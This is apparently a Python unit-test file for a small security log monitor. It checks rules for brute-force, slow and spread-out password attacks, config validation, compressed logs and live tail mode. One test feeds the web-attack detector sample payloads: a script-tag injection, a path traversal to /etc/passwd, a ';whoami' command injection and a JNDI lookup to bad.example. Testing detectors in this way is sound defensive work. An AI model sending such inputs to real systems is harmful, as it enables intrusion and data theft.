"""Tests for the slow, spread-out and web rules, live mode and the command line."""
import contextlib
import gzip
import io
import json
import tempfile
import unittest
from pathlib import Path

import main
from minisiem import config as settings
from minisiem.detector import addresses_to_block, detect_all, detect_many_addresses, detect_slow
from minisiem.logfile import LONGEST_LINE, read_lines
from minisiem.weblog import find_tricks
from tests.test_minisiem import attempts

LINE = "2026-12-21T09:14:{:02}+00:00 web01 sshd[1]: Failed password for root from 203.0.113.9 port 1 ssh2\n"


def run(*arguments):
    """Run the program and return (exit code, what it printed)."""
    output = io.StringIO()
    with contextlib.redirect_stdout(output), contextlib.redirect_stderr(io.StringIO()):
        try:
            code = main.main([str(a) for a in arguments])
        except SystemExit as stopped:
            code = stopped.code
    return code, output.getvalue()


class RuleTests(unittest.TestCase):
    def test_slow_guessing_is_found(self):
        alert, = detect_slow(attempts(20, gap=1800))
        self.assertEqual((alert.rule, alert.count), ("Slow password guessing", 20))
        self.assertEqual(detect_slow(attempts(14, gap=1800)), [])

    def test_a_fast_attack_is_not_also_called_slow(self):
        self.assertEqual(detect_slow(attempts(100, gap=2)), [])
        rules = [a.rule for a in detect_all(attempts(100, gap=2), [], settings.STANDARD)]
        self.assertEqual(rules, ["Brute force"])

    def test_spraying_and_spread_out_attacks(self):
        spray = [attempts(1, start=i * 10, user=f"user{i}")[0] for i in range(8)]
        self.assertEqual([a.rule for a in detect_all(spray, [], settings.STANDARD)], ["Password spraying"])
        spread = [attempts(1, start=i * 10, ip=f"192.0.2.{i}")[0] for i in range(8)]
        self.assertEqual([a.rule for a in detect_all(spread, [], settings.STANDARD)], ["Spread-out attack"])
        self.assertEqual(detect_many_addresses(spread[:4]), [])

    def test_web_attacks(self):
        for target, attack in [("/s?q=%3Cscript%3Ealert(1)", "Cross-site scripting attempt"),
                               ("/f?n=..%2F..%2Fetc%2Fpasswd", "Path traversal attempt"),
                               ("/r?c=x;whoami", "Command injection attempt"),
                               ("/?x=$%7Bjndi:ldap://bad.example/a%7D", "Command injection attempt")]:
            with self.subTest(target):
                self.assertIn(attack, find_tricks(target))
        for target in ["/a/../b", "/online=yes", "/cat?id=1&dog=2", "/javascript-course", "/100%+off"]:
            with self.subTest(target):
                self.assertEqual(find_tricks(target), {})

    def test_ignored_networks_raise_nothing(self):
        config = {**settings.STANDARD, "ignore": ["203.0.113.0/24"]}
        self.assertEqual(detect_all(attempts(50), [], config), [])
        self.assertEqual(len(detect_all(attempts(50, ip="198.51.100.1"), [], config)), 1)

    def test_only_outside_attackers_are_blocked(self):
        events = (attempts(9) + attempts(9, ip="10.0.0.5") + attempts(9, ip="not-an-address")
                  + attempts(20, gap=1800, ip="198.51.100.7"))  # slow, so only medium
        self.assertEqual(addresses_to_block(detect_all(events, [], settings.STANDARD)), ["203.0.113.9"])


class ConfigTests(unittest.TestCase):
    def test_the_real_file_is_fine(self):
        self.assertEqual(settings.load(main.HERE / "config.json"), settings.STANDARD)

    def test_mistakes_are_explained(self):
        for bad in [[], {"typo": 1}, {"window_minutes": 0}, {"window_minutes": True}, {"scan_threshold": 1.5},
                    {"brute_force_threshold": "5"}, {"ignore": "10.0.0.1"}, {"ignore": ["10.0.0.999"]}]:
            with self.subTest(bad), self.assertRaises(ValueError):
                settings.check(bad)


class FileTests(unittest.TestCase):
    def setUp(self):
        folder = tempfile.TemporaryDirectory()
        self.addCleanup(folder.cleanup)
        self.folder = Path(folder.name)

    def test_compressed_logs(self):
        path = self.folder / "auth.log.1.gz"
        with gzip.open(path, "wt") as file:
            file.writelines(LINE.format(i) for i in range(6))
        code, text = run(path, "--json")
        self.assertEqual((code, json.loads(text)["login_attempts"]), (1, 6))

    def test_huge_lines_are_thrown_away(self):
        path = self.folder / "big.log"
        path.write_text(LINE.format(1) + "x" * (LONGEST_LINE * 5) + "\n" + LINE.format(2))
        self.assertEqual([len(line) < 200 for line in read_lines(path)], [True, True, True])
        self.assertEqual("".join(read_lines(path)), LINE.format(1) + LINE.format(2))

    def test_live_mode_reports_each_attack_once(self):
        path = self.folder / "auth.log"
        path.write_text("old line\n")
        steps = [LINE.format(1) + LINE.format(2), LINE.format(3)[:30], LINE.format(3)[30:], LINE.format(4) + LINE.format(5),
                 LINE.format(6), LINE.format(7)]

        def stop():  # called before each look at the file, so it plays the part of the server writing to it
            if not steps:
                return True
            with open(path, "a") as file:
                file.write(steps.pop(0))
            return False
        output = io.StringIO()
        with contextlib.redirect_stdout(output):
            main.watch(path, None, settings.STANDARD, stop)
        lines = output.getvalue().splitlines()
        self.assertEqual(len(lines), 2, lines)
        self.assertIn("[HIGH] Brute force from 203.0.113.9", lines[1])

    def test_live_mode_copes_with_a_new_log(self):
        path = self.folder / "auth.log"
        path.write_text("a long old line that makes this file bigger\n" * 50)
        steps = [lambda: path.write_text("".join(LINE.format(i) for i in range(6))), lambda: None]

        def stop():
            if not steps:
                return True
            steps.pop(0)()
            return False
        output = io.StringIO()
        with contextlib.redirect_stdout(output):
            main.watch(path, None, settings.STANDARD, stop)
        self.assertIn("Brute force", output.getvalue())

    def test_exit_codes_and_block_list(self):
        log, blocked = self.folder / "auth.log", self.folder / "block.txt"
        log.write_text("".join(LINE.format(i) for i in range(6)))
        self.assertEqual(run(log, "--json", "--block-list", blocked)[0], 1)
        self.assertEqual(blocked.read_text(), "203.0.113.9\n")
        log.write_text(LINE.format(1))
        self.assertEqual(run(log, "--json")[0], 0)
        self.assertEqual(run(self.folder / "missing.log")[0], 2)
        log.write_text("nothing useful")
        self.assertEqual(run(log)[0], 2)


if __name__ == "__main__":
    unittest.main()
